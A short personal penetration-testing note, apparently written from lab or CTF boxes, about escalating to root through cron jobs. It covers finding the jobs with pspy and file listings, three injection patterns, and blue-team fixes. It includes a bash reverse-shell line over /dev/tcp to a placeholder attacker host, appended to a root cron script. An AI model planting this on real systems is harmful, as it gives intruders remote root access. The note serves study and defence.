# Cron & Scheduled-Task Injection

A job running as root on a schedule, executing or consuming something I can influence.
~4 boxes.

## Find the job (no root needed)

```bash
timeout 90s ./pspy64          # https://github.com/DominicBreuker/pspy
cat /etc/crontab; ls -la /etc/cron.*; ls -la /var/spool/cron/*
```

`pspy` is how I caught these — it shows root's scheduled commands (and sometimes a
`mysqldump` with creds on the command line) without any privilege.

## The patterns I used

**Writable script run by root.** Append a shell and wait for the next tick:

```bash
echo 'bash -i >& /dev/tcp/KALI/PORT 0>&1' >> /path/to/root_cron_script.sh
```

**Writable file consumed by a root job.** A scheduled task processed uploaded files with a
vulnerable tool — so the upload *was* the trigger (e.g. a metadata-parsing CVE on images
dropped into the watched dir).

**Writable app entry point** invoked by a scheduler — hijacked for lateral movement, then
chained with a second vector for root.

## Root cause & fix

A privileged schedule touching user-writable scripts/dirs, or running vulnerable tooling on
untrusted input.

**Fix (blue team):** root-own every scheduled script and its dir, `root`-writable only;
absolute paths and a clean `PATH`; patch tools that parse untrusted input and sandbox that
processing; FIM on cron/timer definitions.

*— boaz*
